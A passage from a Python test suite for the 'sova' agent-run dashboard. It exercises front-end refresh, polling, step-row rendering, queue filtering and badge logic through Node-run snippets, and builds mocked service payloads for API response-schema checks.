    def test_a_forced_refresh_queued_behind_a_failing_fetch_still_runs(self) -> None:
        script = self._run_page_script(
            """
let release;
gate = new Promise((r) => { release = r; });
nextPayload = new Error('500');
const first = _refreshRun();
const queued = _refreshRun(false, true);
release();
gate = null;
nextPayload = { run: run('running', 'validate'), steps: [] };
await first;
await queued;
await tick();
console.log(JSON.stringify({ fetches, status: els['detail-status'].textContent, queuedForce: _runQueuedForce }));
"""
        )
        out = self._run_node(script, module=True)
        assert out == {"fetches": 2, "status": "running", "queuedForce": False}

    def test_a_waiting_run_that_goes_live_again_is_picked_up_and_reaches_running(self) -> None:
        script = self._run_page_script(
            """
let started = 0;
globalThis._startRunStatusChannel = () => { started++; };
_runStatusChannel = null;
renderRunDetail(run('awaiting_approval', 'review'), []);
const waiting = { status: els['detail-status'].textContent, pushed: _pushedStatus };
nextPayload = { run: run('awaiting_approval', 'review'), steps: [] };
await _checkWaitingRun();
const unchanged = { fetches, renders: spies.renderStepList };
nextPayload = { run: run('running', 'develop'), steps: [] };
await _checkWaitingRun();
const resumed = { status: els['detail-status'].textContent, pushed: _pushedStatus, renders: spies.renderStepList };
const before = fetches;
await _checkWaitingRun();
console.log(JSON.stringify({ waiting, unchanged, resumed, idleFetches: fetches - before }));
"""
        )
        out = self._run_node(script, module=True)
        assert out["waiting"] == {"status": "awaiting_approval", "pushed": "awaiting_approval"}
        assert out["unchanged"] == {"fetches": 1, "renders": 1}, "an unchanged waiting status costs no render"
        assert out["resumed"] == {"status": "running", "pushed": "running", "renders": 2}
        assert out["idleFetches"] == 0, "once the run is live the waiting check does nothing"

    def test_the_waiting_check_rides_visibility_aware_poll_and_the_waiting_list_is_not_live(self) -> None:
        assert "visibilityAwarePoll(_checkWaitingRun, _WAITING_POLL_MS);" in self._RUN_DETAIL
        match = re.search(r"var _WAITING = \[([^\]]*)\];", self._RUN_DETAIL)
        assert match is not None
        waiting = {item.strip().strip("'") for item in match.group(1).split(",") if item.strip()}
        assert waiting == {"paused", "awaiting_approval"}
        assert waiting <= set(re.findall(r"(\w+): 1", self._terminal_decl()))

    def test_a_live_patch_rebuilds_a_changed_step_row_and_keeps_the_output_embed(self) -> None:
        sync = self._function(self._RUN_DETAIL, "_syncStepRow")
        element = self._function(self._RUN_DETAIL, "_stepRowElement")
        script = f"""
function node(label) {{ return {{ label, parentNode: null, remove() {{ if (this.parentNode) this.parentNode.childNodes =
  this.parentNode.childNodes.filter((n) => n !== this); this.parentNode = null; }} }}; }}
function parent(children) {{
  const p = {{ childNodes: children,
    insertBefore(n, ref) {{ n.parentNode = p; p.childNodes.splice(p.childNodes.indexOf(ref), 0, n); }},
    appendChild(n) {{ n.parentNode = p; p.childNodes.push(n); }} }};
  children.forEach((c) => (c.parentNode = p));
  return p;
}}
const embedWrap = node('embed');
let removed = 0;
const origRemove = embedWrap.remove; embedWrap.remove = () => {{ removed++; origRemove.call(embedWrap); }};
const inner = parent([node('old-metrics'), embedWrap]);
const body = {{ firstElementChild: inner, hasEmbed: false,
  replaceChildren(...nodes) {{ body.replaced = nodes.map((n) => n.label || n); }},
  querySelector: (sel) => (sel === '#inline-output-content' && body.hasEmbed ? {{ parentNode: embedWrap }} : null) }};
const header = {{ innerHTML: 'old header', replaceChildren(...nodes) {{ header.innerHTML = nodes.join(''); }} }};
const row = {{ querySelector: (sel) => (sel === '.sova-step-row-header' ? header : body) }};
let builds = 0;
const _stepRowHtml = (s) => {{ builds++; return s.status; }};
globalThis.document = {{ createElement: () => {{
  const tpl = {{ content: {{}} }};
  Object.defineProperty(tpl, 'innerHTML', {{ set(html) {{
    tpl.content.firstElementChild = {{ querySelector: (sel) => (sel === '.sova-step-row-header'
      ? {{ childNodes: ['header:' + html] }}
      : {{ childNodes: [node('new:' + html)], firstElementChild: {{ childNodes: [node('new:' + html)] }} }}) }};
  }} }});
  return tpl;
}} }};
{element}
{sync}
_syncStepRow(row, {{ step_name: 'develop', status: 'failed', error_message: 'boom' }});
const changed = {{ header: header.innerHTML, builds, replaced: body.replaced }};
_syncStepRow(row, {{ step_name: 'develop', status: 'failed', error_message: 'boom' }});
const unchanged = builds;
body.hasEmbed = true;
_syncStepRow(row, {{ step_name: 'develop', status: 'done' }});
console.log(JSON.stringify({{ changed, unchanged, header: header.innerHTML, replaced: body.replaced,
  children: inner.childNodes.map((n) => n.label), embedRemoved: removed,
  embedStillThere: inner.childNodes.includes(embedWrap) }}));
"""
        out = self._run_node(script)
        assert out["changed"] == {"header": "header:failed", "builds": 1, "replaced": ["new:failed"]}
        assert out["unchanged"] == 1, "a row whose data did not change is left alone"
        assert out["header"] == "header:done"
        assert out["replaced"] == ["new:failed"], "a row holding the embed is not rebuilt through replaceChildren"
        assert out["children"] == ["new:done", "embed"], "the siblings are swapped around the embed"
        assert out["embedRemoved"] == 0, "the embed is never detached, so its scroll position survives"
        assert out["embedStillThere"] is True

    def test_the_first_render_seeds_the_step_row_keys_so_the_first_patch_leaves_rows_alone(self) -> None:
        render = self._function(self._RUN_DETAIL, "renderRunDetail")
        assert "_stepKey = JSON.stringify(s)" in render
        assert render.index("renderStepList(steps, run);") < render.index("_stepKey = JSON.stringify(s)")

    def test_a_rebuilt_step_list_gets_the_existing_output_pane_moved_into_it(self) -> None:
        body = self._function(self._RUN_DETAIL, "_showOutput")
        assert "replaceWith(_outputPane)" in body, "a redraw would lose the open folds and the scroll position"
        assert "_outputPaneRun === run.id" in body
        assert "if (el && el === pane) return;" in _js_function(_CORE_JS, "function sovaOutputRenderer()")

    def test_showing_the_output_twice_moves_the_readers_pane_back_instead_of_a_fresh_one(self) -> None:
        show = self._function(self._RUN_DETAIL, "_showOutput")
        script = f"""
var _outputPane = null;
var _outputPaneRun = null;
const dom = {{}};
const targets = [];
const ensures = [];
const _outputRenderer = {{ setTarget: (el) => targets.push(el) }};
const _outputStream = {{ ensure: (id, status) => ensures.push([id, status]) }};
globalThis.document = {{ getElementById: (id) => dom[id] || null }};
function makePane(id) {{
  const p = {{ id, isConnected: true, replaceWith(other) {{ dom[id] = other; other.isConnected = true;
    p.isConnected = false; }} }};
  dom[id] = p;
  return p;
}}
{show}
const original = makePane('inline-output-content');
_showOutput({{ id: 5, status: 'running' }}, 'inline-output-content');
original.isConnected = false;
const fresh = makePane('inline-output-content');
_showOutput({{ id: 5, status: 'running' }}, 'inline-output-content');
const keptOriginal = dom['inline-output-content'] === original && targets[1] === original;
// Another run's rebuilt pane is used as it is.
original.isConnected = false;
const other = makePane('inline-output-content');
_showOutput({{ id: 6, status: 'running' }}, 'inline-output-content');
console.log(JSON.stringify({{ keptOriginal, ensures,
  otherRunKeepsItsPane: dom['inline-output-content'] === other && targets[2] === other }}));
"""
        out = self._run_node(script)
        assert out["keptOriginal"] is True, "the pane the reader folded and scrolled is the one that ends up in the DOM"
        assert out["ensures"] == [[5, "running"], [5, "running"], [6, "running"]]
        assert out["otherRunKeepsItsPane"] is True

    def test_the_log_viewer_tells_the_stream_the_status_of_the_run_it_shows(self) -> None:
        body = _js_function(_module_source("log-viewer"), "export function updateLogTabs(agents)")
        assert "_logStream.ensure(a.run_id, a.status)" in body

    def test_the_output_stream_is_the_shared_helper_with_its_one_finished_rule(self) -> None:
        """A paused run still streams (#1052): the page keeps no finished list or stream code of its own."""
        assert "_OUTPUT_STREAM_DONE" not in self._RUN_DETAIL
        assert "new EventSource" not in self._RUN_DETAIL
        assert "renderMarkdown" not in self._RUN_DETAIL
        assert "sovaOutputStream(_outputRenderer)" in self._RUN_DETAIL
        assert "_TERMINAL" not in self._function(self._RUN_DETAIL, "_showOutput").replace("_STATUS_TERMINAL", "")
        visibility = self._RUN_DETAIL[self._RUN_DETAIL.index("addEventListener('visibilitychange'") :]
        assert "_TERMINAL" not in visibility.replace("_STATUS_TERMINAL", "")

    def test_a_rendered_live_timer_registers_the_shared_ticker_once(self) -> None:
        require_node("node is required to run the elapsed ticker")
        parts = []
        for name in ("liveElapsed", "tickElapsedTimers", "startElapsedTicker"):
            start = _CORE_JS.index(f"function {name}(")
            parts.append(_CORE_JS[start : _CORE_JS.index("\n}\n", start) + 2])
        script = f"""
let polls = [];
const visibilityAwarePoll = (fn, ms) => polls.push([fn.name, ms]);
const formatElapsed = (s) => s + 's';
const nodes = [{{ textContent: '', getAttribute: () => String(Date.now() - 5000) }}];
globalThis.document = {{ querySelectorAll: () => nodes }};
var _elapsedTickerStarted = false;
{chr(10).join(parts)}
const none = liveElapsed(null);
const afterNull = polls.length;
const html = liveElapsed(5);
liveElapsed(9);
tickElapsedTimers();
console.log(JSON.stringify({{ none, afterNull, polls, html: html.includes('sova-status-elapsed'),
  tick: nodes[0].textContent }}));
"""
        out = self._run_node(script)
        assert out["none"] == "0s"
        assert out["afterNull"] == 0, "a static zero renders no timer, so it needs no ticker"
        assert out["polls"] == [["tickElapsedTimers", 1000]], "every timer shares the one ticker"
        assert out["html"] is True
        assert out["tick"] == "5s"

    def test_run_activity_shows_only_the_facts_and_omits_a_missing_last_output(self) -> None:
        require_node("node is required to run the run activity helper")
        parts = []
        for name in ("liveElapsed", "tickElapsedTimers", "startElapsedTicker", "runActivityHtml", "advanceRunStatus"):
            start = _CORE_JS.index(f"function {name}(")
            parts.append(_CORE_JS[start : _CORE_JS.index("\n}\n", start) + 2])
        script = f"""
const visibilityAwarePoll = () => {{}};
const formatElapsed = (s) => s + 's';
var _elapsedTickerStarted = false;
{chr(10).join(parts)}
const text = (html) => html.replace(/<[^>]+>/g, '');
const busy = runActivityHtml({{ time_in_step_known: true, time_in_step_ms: 90400, last_output_age_seconds: 12 }});
const quiet = runActivityHtml({{ time_in_step_known: false, time_in_step_ms: 5000, last_output_age_seconds: 700 }});
const fresh = runActivityHtml({{ time_in_step_known: true, time_in_step_ms: 3000, last_output_age_seconds: null }});
const pushed = {{ time_in_step_ms: 1000, last_output_age_seconds: 5, run_id: 7 }};
const advanced = advanceRunStatus(pushed, Date.now() - 10000);
const attrs = {{ 'data-start': String(Date.now() - 601000) }};
const node = {{ textContent: '', parentElement: null, getAttribute: (a) => attrs[a] ?? null }};
globalThis.document = {{ querySelectorAll: () => [node] }};
tickElapsedTimers();
console.log(JSON.stringify({{ busy: text(busy), quiet: text(quiet), fresh: text(fresh),
  none: runActivityHtml(undefined),
  peach: [busy, quiet, fresh].some((h) => h.includes('peach')), quietAttr: busy.includes('data-quiet-after'),
  ticked: node.textContent, unknown: advanceRunStatus(undefined, 1) === undefined,
  advanced: [advanced.time_in_step_ms >= 11000, advanced.last_output_age_seconds, advanced.run_id,
    pushed.time_in_step_ms] }}));
"""
        out = self._run_node(script)
        assert out["busy"] == "90s in step·last output 12s ago"
        assert out["quiet"] == "last output 700s ago", "a fallback step time is not shown as time in step"
        assert out["fresh"] == "3s in step", "no stored output line yet omits the last-output segment"
        assert out["none"] == ""
        assert out["peach"] is False, "the UI shows the facts and adds no stuck judgment"
        assert out["quietAttr"] is False
        assert out["ticked"] == "601s"
        assert out["unknown"] is True
        assert out["advanced"] == [True, 15, 7, 1000], "a cached push advances by the time since it arrived"

    def test_queue_label_dropdown_leaves_an_unchanged_set_alone_and_reapplies_the_search_on_a_rebuild(self) -> None:
        require_node("node is required to run the queue label dropdown")
        populate = self._function(self._QUEUE, "populateFilterDropdowns")
        filt = self._function(self._QUEUE, "filterLabelDropdown")
        render = self._function(_CORE_JS, "renderIfChanged")
        script = f"""
let writes = 0;
const container = {{ _html: '',
  get innerHTML() {{ return this._html; }},
  set innerHTML(v) {{ writes++; this._html = v; }} }};
const search = {{ value: '' }};
const plain = {{ innerHTML: '' }};
const optionEls = () => [...container._html.matchAll(/data-label="([^"]*)"/g)].map((m) => ({{
  style: {{}}, getAttribute: () => m[1] }}));
globalThis.document = {{
  getElementById: (id) => (id === 'label-dropdown-items' ? container : id === 'label-dropdown-search' ? search : plain),
  querySelectorAll: () => (lastOptions = optionEls()),
}};
let lastOptions = [];
const escapeHtml = (s) => String(s);
const stateGroupOrder = [];
let activeFilters = {{ labels: [] }};
let queueData = [{{ state: 's', labels: ['bug', 'docs', 'agent:ready'] }}];
const getQueueData = () => queueData;
{render}
{filt}
{populate}
populateFilterDropdowns();
const first = writes;
populateFilterDropdowns();
const unchanged = writes === first;
search.value = 'do';
populateFilterDropdowns();
const stillUnchanged = writes === first;
activeFilters = {{ labels: ['bug'] }};
queueData = [{{ state: 's', labels: ['bug', 'docs', 'ui'] }}];
populateFilterDropdowns();
const display = lastOptions.map((o) => o.style.display);
const checkedBug = /value="bug"[^>]*checked/.test(container._html);
console.log(JSON.stringify({{ unchanged, stillUnchanged, rebuilt: writes === first + 1, display, checkedBug }}));
"""
        out = self._run_node(script)
        assert out["unchanged"] is True
        assert out["stillUnchanged"] is True, "typing in the search survives a poll with the same labels"
        assert out["rebuilt"] is True
        assert out["display"] == ["none", "", "none"], "bug and ui are hidden by the search 'do', docs stays"
        assert out["checkedBug"] is True


class TestRefreshPaths:
    def _run(self, tmp_path: Path, scenario: str) -> dict:
        require_node("node is required to run the page modules")
        script = tmp_path / "scenario.mjs"
        script.write_text(_LOG_HARNESS_PRELUDE + scenario, encoding="utf-8")
        proc = subprocess.run(
            ["node", str(script), str(_STATIC)], capture_output=True, text=True, timeout=60, check=False
        )
        assert proc.returncode == 0, proc.stderr
        return json.loads(proc.stdout)

    def test_the_work_page_has_one_coderabbit_display_and_no_poll_for_it(self) -> None:
        """The header tile is the only CodeRabbit display: the old widget, its script and its 5-minute sync poll
        are gone, and the tile adds no poll of its own (a stale GET refreshes the count on the server)."""
        assert "cr-quota-widget" not in _WORK_TEMPLATE.read_text(encoding="utf-8")
        tracker = _module_source("pr-tracker")
        for gone in ("_loadCrQuota", "_syncCrQuota", "sync-cr-quota", "cr-quota", "mountSettingControls"):
            assert gone not in tracker
        header = _module_source("work/header")
        assert "visibilityAwarePoll" not in header
        assert "setInterval(" not in header

    def test_the_sidebar_and_board_do_not_keep_a_residual_poll_for_what_the_socket_carries(self) -> None:
        source = _module_source("work/board")
        assert "onFallbackPoll: " in source
        assert "onOpen: " in source
        assert "visibilityAwarePoll(" not in source
        sidebar = re.search(r"function _initSidebarSocket\(\) \{(.*?)\n\}", _CORE_JS, re.DOTALL)
        assert sidebar is not None
        assert "onFallbackPoll: _catchUpSidebar" in sidebar.group(1)
        start_fn = _CORE_JS.split("function startSidebarPolling")[1].split("function _initSidebarSocket")[0]
        assert "/agents/active" not in start_fn


class TestLaunchModalBadgeAndTooltip:
    """The launch modal recolours its complexity badge in place and puts the disabled-model reason on a wrapper."""

    def test_the_llm_model_tooltip_wrapper_is_in_the_template(self) -> None:
        html = _WORK_TEMPLATE.read_text(encoding="utf-8")
        assert re.search(r'<div id="launch-llm-model-tip"[^>]*>\s*<select id="launch-llm-model"', html)

    def test_the_complexity_badge_span_carries_the_badge_component(self) -> None:
        html = _WORK_TEMPLATE.read_text(encoding="utf-8")
        assert re.search(r'<span id="launch-complexity" class="sova-badge\b', html)

    def test_the_badge_starts_in_the_same_neutral_pair_the_script_falls_back_to(self) -> None:
        """No tier looks the same before and after the script runs."""
        html = _WORK_TEMPLATE.read_text(encoding="utf-8")
        start = re.search(r'<span id="launch-complexity" class="sova-badge ([^"]*)"', html)
        fallback = re.search(r"^\s*'gray':\s*'([^']*)',", _CORE_JS[_CORE_JS.index("var STATE_BADGE_CLASSES") :], re.M)
        assert start is not None
        assert fallback is not None
        assert start.group(1) == fallback.group(1), "the template's pair is the registry's gray (unknown) badge"

    def _badge(self, tier: str | None) -> tuple[list[str], str]:
        """The badge's classes and text after `_setComplexityBadge`, starting from the template's own span."""
        require_node("node is required to run the launch modal helpers")
        start = re.search(r'<span id="launch-complexity" class="([^"]*)"', _WORK_TEMPLATE.read_text(encoding="utf-8"))
        assert start is not None
        src = _module_source("launch-modal")
        badge = _js_function(src, "function _setComplexityBadge(")
        re_start = _CORE_JS.index("var _COLOR_CLASS_RE = ")
        color_re = _CORE_JS[re_start : _CORE_JS.index(";\n", re_start) + 2]
        core = "".join(
            _js_function(_CORE_JS, f"function {name}(")
            for name in ("setColorClasses", "sovaColor", "stateHex", "tokenClasses", "displayRow", "displayEntry")
        )
        tables = "".join(
            _CORE_JS[_CORE_JS.index(f"var {name} = ") : _CORE_JS.index("\n};\n", _CORE_JS.index(f"var {name} = ")) + 4]
            for name in ("STATE_BADGE_CLASSES", "TOKEN_CLASSES", "_STATE_HEX_KEYS")
        )
        registry = f"globalThis.window = globalThis; window.SOVA_DISPLAY = {json.dumps(display_payload())};"
        script = (
            registry + color_re + core + tables + badge + f"var names = {json.dumps(start.group(1).split())};"
            "var el = {textContent: '', classList: {"
            "  add: function(x) { if (names.indexOf(x) === -1) names.push(x); },"
            "  remove: function(x) { names = names.filter(function(y) { return y !== x; }); }}};"
            "Object.defineProperty(el.classList, 'length', {get: function() { return names.length; }});"
            "for (var i = 0; i < 8; i++) (function(i) {"
            "  Object.defineProperty(el.classList, i, {get: function() { return names[i]; }}); })(i);"
            f"_setComplexityBadge(el, {json.dumps(tier)});"
            "console.log(JSON.stringify([names, el.textContent]));"
        )
        proc = subprocess.run(["node", "-e", script], capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        names, text = json.loads(proc.stdout)
        return names, text

    def test_a_known_tier_swaps_only_the_colour_pair(self) -> None:
        assert self._badge("simple") == (["sova-badge", "bg-accent-teal/20", "text-accent-teal"], "Simple")

    @pytest.mark.parametrize(("tier", "text"), [(None, "Unknown"), ("", "Unknown"), ("huge", "huge")])
    def test_an_unknown_tier_renders_gray(self, tier: str | None, text: str) -> None:
        """A missing tier reads the registry's Unknown entry, as the Specs page and the drawer show it."""
        assert self._badge(tier) == (["sova-badge", "bg-gray-600/30", "text-gray-400"], text)


class TestQueueSearchFromUrl:
    """A ?q= link or reload reaches the same search as typing it: both are trimmed and lowercased before matching."""

    _SCRIPT = """
import { pathToFileURL } from 'node:url';
const listeners = {};
const el = (id) => ({ id, value: '', addEventListener: (t, fn) => { listeners[id + ':' + t] = fn; } });
const els = {};
globalThis.window = { location: { search: process.argv[3], href: 'http://x/queue' + process.argv[3] } };
globalThis.document = { getElementById: (id) => (els[id] = els[id] || el(id)), addEventListener() {} };
const filters = await import(pathToFileURL(process.argv[2]).href);
filters.init();
const out = { input: els['filter-search'].value, matched: filters.getFilteredItems().map((i) => i.issue) };
console.log(JSON.stringify(out));
"""

    _QUEUE_STUB = (
        "const items = [{ issue: 1, title: 'Fix the login', labels: [] },\n"
        "  { issue: 2, title: 'Add docs', labels: [] }];\n"
        "export const getQueueData = () => items;\n"
        "export const stateGroupOrder = [];\n"
        "export function clearSelection() {}\n"
        "export function renderFilteredQueue() {}\n"
        "export function updateSelectionUI() {}\n"
    )

    def test_an_uppercase_query_in_the_url_matches_like_typed_text(self, tmp_path: Path) -> None:
        require_node("node is required to run the queue filters")
        queue = tmp_path / "pages" / "queue"
        queue.mkdir(parents=True)
        (tmp_path / "components").mkdir()
        shutil.copy(_PAGES_JS / "queue" / "filters.js", queue / "filters.js")
        (queue / "queue.js").write_text(self._QUEUE_STUB, encoding="utf-8")
        (tmp_path / "components" / "actions.js").write_text("export function registerActions() {}\n", encoding="utf-8")
        script = tmp_path / "run.mjs"
        script.write_text(self._SCRIPT, encoding="utf-8")
        proc = subprocess.run(
            ["node", str(script), str(queue / "filters.js"), "?q=%20FIX%20"],
            capture_output=True,
            text=True,
            timeout=30,
            check=False,
        )
        assert proc.returncode == 0, proc.stderr
        # The box shows what the link carried; the match ignores case and surrounding spaces.
        assert json.loads(proc.stdout) == {"input": " FIX ", "matched": [1]}


# The Agents page's JSON routes and the three the typing issue names (#1385): each answers with a named
# response model, so the OpenAPI document describes the payload the page reads.
_TYPED_ROUTES: tuple[tuple[str, str], ...] = (
    ("GET", "/api/agents/work-items"),
    ("GET", "/api/agents/next-tasks"),
    ("GET", "/api/agents/active"),
    ("GET", "/api/agents/interrupted"),
    ("POST", "/api/agents/interrupted/dismiss"),
    ("POST", "/api/agents/start"),
    ("GET", "/api/agents/issue/{issue_number}/complexity"),
    ("POST", "/api/agents/planner/create-issues"),
    ("GET", "/api/auth/status"),
    ("GET", "/api/connections"),
    ("GET", "/api/handoff"),
    ("GET", "/api/models/available"),
    ("GET", "/api/resources/system/metrics"),
    ("GET", "/api/prs/open"),
    ("GET", "/api/work/history"),
)
_NOW = "2026-12-09T10:00:00+00:00"

# The ``apiUrl()`` calls in static/js/pages/agents/ whose argument is computed, not a string literal, and the route
# each one reaches. A new computed call fails TestAgentsPageResponseSchemas until it is listed here.
_COMPUTED_AGENTS_API_CALLS: dict[str, str] = {
    "complexityUrl": "/api/agents/issue/{issue_number}/complexity",
    "_query(": "/api/work/history",
}


def _agents_page_api_paths() -> set[str]:
    """The ``/api`` paths the Agents page modules fetch: every literal ``apiUrl('...')`` (query string dropped) plus
    the routes of the computed calls listed in ``_COMPUTED_AGENTS_API_CALLS``."""
    source = "\n".join(p.read_text(encoding="utf-8") for p in sorted(AGENTS_PAGE_JS_DIR.rglob("*.js")))
    paths = set()
    for argument in re.findall(r"apiUrl\(([^)]*)\)", source):
        literal = re.fullmatch(r"'(/[^'?]*)(?:\?[^']*)?'", argument.strip())
        if literal:
            paths.add("/api" + literal.group(1))
            continue
        computed = [route for marker, route in _COMPUTED_AGENTS_API_CALLS.items() if argument.startswith(marker)]
        assert computed, f"apiUrl({argument}) is computed: list the route it reaches in _COMPUTED_AGENTS_API_CALLS"
        paths.update(computed)
    return paths


def _response_model_names(model: object) -> set[str]:
    """The class names behind a route's response model: one, or each member of a union (``A | B``, ``Union[A, B]``,
    ``Optional[A]``); a member without a class name fails with a message naming it."""
    import typing

    members = typing.get_args(model) if typing.get_origin(model) in (typing.Union, types.UnionType) else (model,)
    names = set()
    for member in members:
        name = getattr(member, "__name__", None)
        assert name is not None, f"response model member {member!r} has no class name"
        names.add(name)
    return names


def _schema_refs(schema: object) -> set[str]:
    """Every component name a JSON schema fragment references."""
    if isinstance(schema, dict):
        refs = {schema["$ref"].rsplit("/", 1)[-1]} if "$ref" in schema else set()
        return refs.union(*(_schema_refs(value) for value in schema.values()))
    if isinstance(schema, list):
        return set().union(*(_schema_refs(value) for value in schema))
    return set()


async def _seed_runs() -> None:
    """One interrupted run with a confidence score and a resource summary, and one finished PR run."""
    from datetime import datetime, timezone
    from decimal import Decimal

    from sova.db.models import ResourceSummaryRecord, TaskRun
    from sova.db.session import get_session

    now = datetime.now(timezone.utc)
    async with await get_session() as session, session.begin():
        interrupted = TaskRun(
            issue_number="42",
            role="developer",
            status="interrupted",
            current_step="develop",
            branch_name="feat/issue-42",
            pr_number=7,
            total_cost_usd=Decimal("1.25"),
            error_message="Dashboard restarted",
            assessment_json={"confidence_score": 8, "confidence_details": {"tests": "pass"}},
            started_at=now,
            ended_at=now,
        )
        session.add(interrupted)
        await session.flush()
        session.add(
            ResourceSummaryRecord(task_run_id=interrupted.id, peak_cpu_percent=42.5, peak_memory_rss_bytes=1024)
        )
        session.add(
            TaskRun(
                issue_number="42",
                role="developer",
                status="done",
                current_step="complete",
                pr_number=7,
                total_cost_usd=Decimal("0.50"),
                started_at=now,
                ended_at=now,
            )
        )


async def _interrupted_payload(tmp_path: Path) -> dict:
    from sova.dashboard.services.run_service import get_interrupted_runs_and_total

    await _seed_runs()
    runs, total = await get_interrupted_runs_and_total()
    assert {"confidence_score", "peak_cpu_percent"} <= runs[0].keys()  # the optional keys are in the payload
    return {"interrupted": runs, "total": total}


async def _history_payload(tmp_path: Path) -> dict:
    from sova.dashboard.services.work_service import get_work_history
    from sova.db.session import get_session

    await _seed_runs()
    async with await get_session() as session, session.begin():
        return dict(await get_work_history(session, status="done"))


async def _grouped_history_payload(tmp_path: Path) -> dict:
    from sova.dashboard.services.work_history_service import get_grouped_history
    from sova.db.session import get_session

    await _seed_runs()
    async with await get_session() as session, session.begin():
        payload = dict(await get_grouped_history(session))
    payload["groups"] = [{**group, "title": "Fix the login"} for group in payload["groups"]]
    assert payload["groups"][0]["runs"]
    return payload


# The builders below run the real service (the payload the route serializes), with fakes only for what reaches
# outside the process (GitHub, the LLM CLI, psutil-free pool state), so a key the service emits and its schema
# lacks is lost in the round trip. A few routes keep a literal: see the comment on _ROUND_TRIP_PAYLOADS.


def _pool_agent(run_id: int, issue: str) -> object:
    """An in-memory pool agent with one resource sample, as ``start_agent()`` registers it."""
    from sova.runs.pool import AgentState

    collector = MagicMock(samples=[types.SimpleNamespace(cpu_percent=12.5, memory_rss_bytes=2048)])
    return AgentState(
        run_id=run_id, issue=issue, role="developer", process=MagicMock(pid=4242), resource_collector=collector
    )


async def _active_payload(tmp_path: Path) -> dict:
    """``get_unified_agents()`` with a pool agent, a recently completed one and a just-started CLI run."""
    from datetime import datetime, timezone

    from sova.db.models import TaskRun
    from sova.db.session import get_session
    from sova.runs.lifecycle import get_unified_agents
    from sova.runs.pool import CompletedAgent, get_project_agents

    async with await get_session() as session, session.begin():
        external = TaskRun(
            issue_number=None, role="developer", status="running", pid=4343, started_at=datetime.now(timezone.utc)
        )
        session.add(external)
    pa = get_project_agents()
    pa.agents[900001] = _pool_agent(900001, "42")
    completed = CompletedAgent(run_id=900002, issue="41", role="reviewer", status="done", cost=0.3)
    pa.recently_completed.append(completed)
    try:
        with patch("sova.runs.recovery._is_process_alive", return_value=True):
            payload = dict(await get_unified_agents())
    finally:
        pa.agents.pop(900001, None)
        if completed in pa.recently_completed:
            pa.recently_completed.remove(completed)
    sources = {agent["source"] for agent in payload["agents"]}
    # every branch is in the payload
    assert sources == {"dashboard", "external"}
    assert payload["completed"]
    return payload


async def _system_metrics_payload(tmp_path: Path) -> dict:
    """``get_system_metrics()`` plus ``with_agent_variants()``, as the route answers, with one pool agent."""
    import sova.monitoring.system_metrics as system_metrics
    from sova.dashboard.services.resource_service import with_agent_variants
    from sova.runs.pool import get_project_agents

    pa = get_project_agents()
    pa.agents[900003] = _pool_agent(900003, "42")
    system_metrics._metrics_cache.clear()
    try:
        payload = await with_agent_variants(system_metrics.get_system_metrics())
    finally:
        pa.agents.pop(900003, None)
        system_metrics._metrics_cache.clear()
    assert payload["available"]
    assert payload["agents"]
    return dict(payload)


async def _work_items_payload(tmp_path: Path) -> dict:
    """``get_work_items()`` on its degraded path (no config, tracker and PR listing down, GitHub unreachable), plus the
    snapshot metadata the route adds."""
    import time

    from sova.dashboard.services import work_item_service
    from sova.dashboard.services.snapshot_service import Snapshot

    svc = "sova.dashboard.services.work_item_service"
    with (
        patch(f"{svc}._load_config_or_none", return_value=None),
        patch(f"{svc}._fetch_all_sources", AsyncMock(return_value=([], None, [], {"agents": [], "completed": []}))),
        patch(f"{svc}._load_graph_or_none", AsyncMock(return_value=None)),
        patch(f"{svc}.fetch_sova_verdicts", AsyncMock(return_value={})),
        patch(
            "sova.supervisor.network_health.get_connectivity_status",
            return_value=types.SimpleNamespace(is_down=True, down_for_seconds=42.0),
        ),
    ):
        payload = await work_item_service.get_work_items(tmp_path)
    assert payload["api_health"]["status"] == "unreachable"
    snapshot = Snapshot(payload=dict(payload), digest="d", built_at=time.monotonic(), failed_at=time.monotonic())
    snapshot.last_error = "tracker down"
    return {**payload, "snapshot": snapshot.meta()}


async def _auth_status_payload(tmp_path: Path) -> dict:
    """``get_auth_status()`` for a logged-in provider that reports an account (and a field it must not leak)."""
    from sova.dashboard.services import setup_service

    provider = MagicMock()
    provider.check_available = AsyncMock(return_value=(True, "ok"))
    provider.get_auth_details = AsyncMock(
        return_value={"email": "octo@example.test", "subscriptionType": "max", "token": "secret"}
    )
    cfg = types.SimpleNamespace(llm=types.SimpleNamespace(provider="claude-code", api_key=""))
    setup_service._auth_status_cache.clear()
    try:
        with (
            patch.object(setup_service, "load_config", return_value=cfg),
            patch("sova.llm.provider.create_provider", return_value=provider),
        ):
            payload = await setup_service.get_auth_status(tmp_path)
    finally:
        setup_service._auth_status_cache.clear()
    assert payload["account"] == {"email": "octo@example.test", "subscriptionType": "max"}
    return dict(payload)


async def _connections_payload(tmp_path: Path) -> dict:
    """``get_connection_catalog()`` with every candidate checked (the claude-code one carries ``routing_backend``)."""
    from sova.dashboard.services import setup_service

    cfg = types.SimpleNamespace(
        llm=types.SimpleNamespace(provider="claude-code", model="", api_base="", api_key=""),
        agent=types.SimpleNamespace(runtime="claude-code"),
    )
    with (
        patch.object(setup_service, "load_config", return_value=cfg),
        patch.object(setup_service, "_check_llm_candidate", AsyncMock(return_value={"available": True, "detail": ""})),
        patch.object(
            setup_service, "_check_runtime_candidate", AsyncMock(return_value={"available": False, "detail": "no"})
        ),
        patch.object(setup_service, "_claude_cli_backend", return_value="firstParty"),
        patch("sova.llm.keyring_store.is_keyring_available", return_value=True),
    ):
        payload = await setup_service.get_connection_catalog(tmp_path)
    assert any("routing_backend" in entry for entry in payload["llm_providers"])
    return dict(payload)


async def _handoff_payload(tmp_path: Path) -> dict:
    """``read_handoff()`` over a project with one handoff, one unreadable file and one schema-invalid file."""
    from sova.runs import handoff_store

    handoff = {"issue": "42", "actions": [{"id": "review", "label": "Review"}], "extra": {"a": 1}}

    def all_handoffs(*, unreadable_out: list[str], schema_invalid_out: list[str]) -> list[dict]:
        unreadable_out.append("handoff-9.json")
        schema_invalid_out.append("handoff-8.json")
        return [handoff]

    with patch.object(handoff_store, "get_all_handoffs", side_effect=all_handoffs):
        return dict(await handoff_store.read_handoff(None))


async def _models_payload(tmp_path: Path) -> dict:
    """``get_available_models()`` on the runtime layer, whose payload adds ``honours_model_override``."""
    from sova.settings import model_catalog

    runtime = MagicMock(honours_model_override=True)
    runtime.list_available_models = AsyncMock(return_value=["claude-opus-5"])
    cfg = types.SimpleNamespace(agent=types.SimpleNamespace(runtime="claude-code"), codex=None)
